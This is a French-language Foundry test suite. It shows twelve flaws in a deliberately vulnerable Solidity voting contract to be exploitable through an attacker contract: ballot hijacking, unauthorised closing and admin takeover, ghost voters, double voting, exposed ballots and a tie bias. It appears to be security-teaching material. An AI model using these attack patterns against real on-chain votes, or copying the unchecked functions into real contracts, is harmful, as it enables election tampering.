// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test} from "forge-std/Test.sol";
import {DemosVote} from "../src/DemosVote_vulnerable.sol";
import {DemosVoteAttaquant} from "../src/DemosVote_Attaquant.sol";

// Etape 2 : chaque test prouve qu'une faille est exploitable sur le contrat vulnerable.
contract AttaquesTest is Test {
    event ResultatFinal(string gagnant, uint nombreVotes);

    DemosVote vote;
    DemosVoteAttaquant attaquant;
    address alice = makeAddr("alice");
    address fantome = makeAddr("fantome");

    function setUp() public {
        vote = new DemosVote(); // administrateur = ce contrat de test
        attaquant = new DemosVoteAttaquant(address(vote));
    }

    function _deuxOptions() internal pure returns (string[] memory o) {
        o = new string[](2);
        o[0] = "Oui";
        o[1] = "Non";
    }

    function _troisOptions() internal pure returns (string[] memory o) {
        o = new string[](3);
        o[0] = "A";
        o[1] = "B";
        o[2] = "C";
    }

    // Reference : le flux legitime fonctionne
    function test_base_voteLegitime() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        vm.prank(alice);
        vote.voter(0);
        assertEq(vote.obtenirResultat(0), 1);
        assertEq(vote.totalVotes(), 1);
    }

    // F1 : n'importe qui redefinit le scrutin
    function test_F1_redefinitionDuScrutin() public {
        vote.creerScrutin("Question officielle", _deuxOptions(), 24);
        attaquant.f1_redefinirScrutin("Question piratee", _troisOptions(), 1);
        assertEq(vote.obtenirQuestion(), "Question piratee");
    }

    // F2 : reset incomplet. totalVotes n'est pas remis a zero, les resultats au-dela
    // de la nouvelle longueur restent lisibles, et aVote persiste.
    function test_F2_resetIncomplet() public {
        vote.creerScrutin("Scrutin 1", _troisOptions(), 24);
        vote.inscrireElecteur(alice);
        vm.prank(alice);
        vote.voter(2);

        attaquant.f1_redefinirScrutin("Scrutin 2", _deuxOptions(), 24);

        assertEq(vote.totalVotes(), 1);          // jamais reinitialise
        assertEq(vote.obtenirResultat(2), 1);    // resultat de l'ancien scrutin encore lisible
        vm.prank(alice);
        vm.expectRevert("A deja vote");          // alice est bloquee dans le nouveau scrutin
        vote.voter(0);
    }

    // F3 : cloture immediate par n'importe qui
    function test_F3_clotureParNimporteQui() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        attaquant.f3_cloturer(); // avant la date de fin
        (, , , bool actif, ) = vote.scrutin();
        assertFalse(actif);
        vm.prank(alice);
        vm.expectRevert("Le scrutin n'est pas actif");
        vote.voter(0);
    }

    // F4 (a) : prolongation illimitee
    function test_F4_prolongationIllimitee() public {
        vote.creerScrutin("Q", _deuxOptions(), 1);
        vote.inscrireElecteur(alice);
        attaquant.f4_modifierDuree(100000); // environ 11 ans
        vm.warp(block.timestamp + 30 days); // la date initiale est depassee depuis longtemps
        vm.prank(alice);
        vote.voter(0);
        assertEq(vote.obtenirResultat(0), 1);
    }

    // F4 (b) : raccourcissement a zero, qui ferme le vote immediatement
    function test_F4_raccourcissementAZero() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        attaquant.f4_modifierDuree(0);
        vm.warp(block.timestamp + 1);
        vm.prank(alice);
        vm.expectRevert("Vote ferme");
        vote.voter(0);
    }

    // F5 : prise de controle de l'administration
    function test_F5_prisedeControleAdmin() public {
        attaquant.f5_prendreAdministration();
        assertEq(vote.administrateur(), address(attaquant));
    }

    // F6 : annulation par n'importe qui, sans evenement
    function test_F6_annulationSansControle() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        vm.prank(alice);
        vote.voter(0);
        attaquant.f6_annuler();
        (, , , bool actif, ) = vote.scrutin();
        assertFalse(actif);
        assertEq(vote.obtenirResultat(0), 1); // le vote deja exprime reste compte
    }

    // F7 : inscription d'un electeur fantome qui vote ensuite
    function test_F7_electeurFantome() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        attaquant.f7_inscrireFantome(fantome);
        (bool inscrit, , ) = vote.electeurs(fantome);
        assertTrue(inscrit);
        vm.prank(fantome);
        vote.voter(1);
        assertEq(vote.obtenirResultat(1), 1);
    }

    // F8 : reinscription qui remet aVote a false, puis double vote
    function test_F8_doubleVoteParReinscription() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        vm.prank(alice);
        vote.voter(0);
        attaquant.f8_reinscrire(alice);
        vm.prank(alice);
        vote.voter(1);
        assertEq(vote.obtenirResultat(0), 1);
        assertEq(vote.obtenirResultat(1), 1);
        assertEq(vote.totalVotes(), 2); // un electeur, deux votes comptes
    }

    // F9 : desinscription apres vote. Le vote reste compte, puis reinscription et nouveau vote
    function test_F9_voteConserveApresDesinscription() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        vm.prank(alice);
        vote.voter(0);
        attaquant.f9_desinscrire(alice);
        (bool inscrit, bool aVote, uint choix) = vote.electeurs(alice);
        assertFalse(inscrit);
        assertFalse(aVote);
        assertEq(choix, 0);
        assertEq(vote.obtenirResultat(0), 1); // vote sans electeur associe
        vote.inscrireElecteur(alice);
        vm.prank(alice);
        vote.voter(1);
        assertEq(vote.totalVotes(), 2);
    }

    // F10 : le choix de chaque electeur est lisible par tous
    function test_F10_votesLisibles() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        vm.prank(alice);
        vote.voter(1);
        (, bool aVote, uint choix) = vote.electeurs(alice);
        assertTrue(aVote);
        assertEq(choix, 1);
    }

    // F11 (a) : un scrutin sans option se cree, mais sa cloture echoue
    function test_F11_sansOption_clotureImpossible() public {
        string[] memory vide = new string[](0);
        vote.creerScrutin("Q", vide, 24);
        vm.expectRevert();
        vote.cloturerScrutin();
    }

    // F11 (b) : duree nulle, le scrutin est ferme des sa creation
    function test_F11_dureeNulle() public {
        vote.creerScrutin("Q", _deuxOptions(), 0);
        vote.inscrireElecteur(alice);
        vm.warp(block.timestamp + 1);
        vm.prank(alice);
        vm.expectRevert("Vote ferme");
        vote.voter(0);
    }

    // F12 : egalite masquee, l'option 0 est declaree gagnante
    function test_F12_egaliteMasquee() public {
        vote.creerScrutin("Q", _deuxOptions(), 24);
        vote.inscrireElecteur(alice);
        vote.inscrireElecteur(fantome);
        vm.prank(alice);
        vote.voter(0);
        vm.prank(fantome);
        vote.voter(1);
        vm.expectEmit(false, false, false, true);
        emit ResultatFinal("Oui", 1);
        vote.cloturerScrutin();
    }
}
